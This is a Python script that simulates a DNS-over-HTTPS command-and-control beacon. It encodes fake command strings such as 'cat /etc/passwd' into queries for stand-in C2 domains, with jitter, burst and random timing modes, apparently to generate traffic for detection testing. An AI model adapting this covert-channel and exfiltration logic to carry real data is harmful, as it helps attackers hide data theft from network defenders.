import argparse
import base64
import random
import time
from random import gauss

import requests

FAKE_COMMANDS = [
    "whoami", "ls /tmp", "id", "hostname", "ifconfig",
    "cat /etc/passwd", "ps aux", "netstat -an", "uname -a", "env",
]

ENCODERS = {
    "b32":  lambda s: base64.b32encode(s.encode()).decode().rstrip("=").lower(),
    "b64":  lambda s: base64.b64encode(s.encode()).decode().replace("=", "").replace("+", "-").replace("/", "_"),
    "hex":  lambda s: s.encode().hex(),
}

# DNS QTYPE codes for the wire format
QTYPE_A    = b"\x00\x01"
QTYPE_TXT  = b"\x00\x10"
QTYPE_AAAA = b"\x00\x1c"
QTYPE_MX   = b"\x00\x0f"

QTYPES = {"A": QTYPE_A, "TXT": QTYPE_TXT, "AAAA": QTYPE_AAAA, "MX": QTYPE_MX}


def build_domain(cmd: str, encoding: str, record_type: str) -> str:
    encoded = ENCODERS[encoding](cmd)
    if record_type == "TXT":
        # Longer labels, data in single subdomain
        return f"txt.{encoded[:40]}.exfil.c2.local"
    elif record_type == "AAAA":
        # Shorter label to fit IPv6 lookup format
        return f"{encoded[:20]}.v6.c2.local"
    elif record_type == "MX":
        return f"mail.{encoded[:32]}.c2.local"
    else:  # A record (default)
        return f"{encoded[:32]}.covert.example.com"


def send_doh_query(resolver: str, domain: str, record_type: str = "A") -> None:
    headers = {
        "Content-Type": "application/dns-message",
        "Accept": "application/dns-message",
    }

    def encode_dns_name(name: str) -> bytes:
        parts = name.encode().split(b".")
        encoded = b""
        for part in parts:
            encoded += bytes([len(part)]) + part
        return encoded + b"\x00"

    qname = encode_dns_name(domain)
    qtype = QTYPES.get(record_type, QTYPE_A)
    dns_query = (
        b"\x00\x01"  # Transaction ID
        b"\x01\x00"  # Flags: standard query
        b"\x00\x01"  # Questions: 1
        b"\x00\x00\x00\x00\x00\x00"
        + qname + qtype + b"\x00\x01"
    )

    try:
        resp = requests.post(resolver, headers=headers, data=dns_query, timeout=10, verify=False)
        print(f"[DoH] {record_type} query '{domain[:40]}' -> HTTP {resp.status_code}")
    except requests.RequestException as exc:
        print(f"[DoH] Request failed: {exc}")


def sleep_normal(interval):  time.sleep(interval)
def sleep_jitter(interval):  time.sleep(max(0.1, interval + gauss(0, interval * 0.3)))
def sleep_random(interval):
    delay = random.choice([
        random.uniform(0.1, interval * 0.8),
        random.uniform(interval * 0.8, interval * 2.5),
        random.uniform(interval * 2.5, interval * 6.0),
    ])
    time.sleep(max(0.1, delay))


def run_burst(resolver, commands, cmd_index, interval, encoding, record_type):
    count = random.randint(3, 6)
    for _ in range(count):
        cmd = commands[cmd_index % len(commands)]
        send_doh_query(resolver, build_domain(cmd, encoding, record_type), record_type)
        cmd_index += 1
        time.sleep(random.uniform(0.05, 0.4))
    time.sleep(interval * random.uniform(3, 7))
    return cmd_index


def run_random(resolver, commands, cmd_index, interval, encoding, record_type):
    if random.random() < 0.35:
        return run_burst(resolver, commands, cmd_index,
                         max(0.5, interval * random.uniform(0.5, 1.5)),
                         encoding, record_type)
    cmd = commands[cmd_index % len(commands)]
    send_doh_query(resolver, build_domain(cmd, encoding, record_type), record_type)
    cmd_index += 1
    sleep_random(interval)
    return cmd_index


def main():
    parser = argparse.ArgumentParser(description="DoH-based C2 beacon (multi-variant)")
    parser.add_argument("--resolver", default="https://1.1.1.1/dns-query")
    parser.add_argument("--target", default=None)
    parser.add_argument("--interval", type=float, default=5.0)
    parser.add_argument("--mode", choices=["normal", "jitter", "burst", "random"], default="normal")
    parser.add_argument("--record-type", choices=["A", "TXT", "AAAA", "MX"], default="A",
                        help="DNS record type to query (default: A)")
    parser.add_argument("--encoding", choices=["b32", "b64", "hex"], default="b32",
                        help="Payload encoding (default: b32)")
    args = parser.parse_args()

    import urllib3; urllib3.disable_warnings()

    print(f"[DoH] resolver={args.resolver} mode={args.mode} "
          f"record={args.record_type} encoding={args.encoding}")

    cmd_index = 0
    while True:
        if args.mode == "burst":
            cmd_index = run_burst(args.resolver, FAKE_COMMANDS, cmd_index, args.interval,
                                  args.encoding, args.record_type)
        elif args.mode == "random":
            cmd_index = run_random(args.resolver, FAKE_COMMANDS, cmd_index, args.interval,
                                   args.encoding, args.record_type)
        else:
            cmd = FAKE_COMMANDS[cmd_index % len(FAKE_COMMANDS)]
            send_doh_query(args.resolver, build_domain(cmd, args.encoding, args.record_type),
                           args.record_type)
            cmd_index += 1
            if args.mode == "normal":
                sleep_normal(args.interval)
            else:
                sleep_jitter(args.interval)


if __name__ == "__main__":
    main()
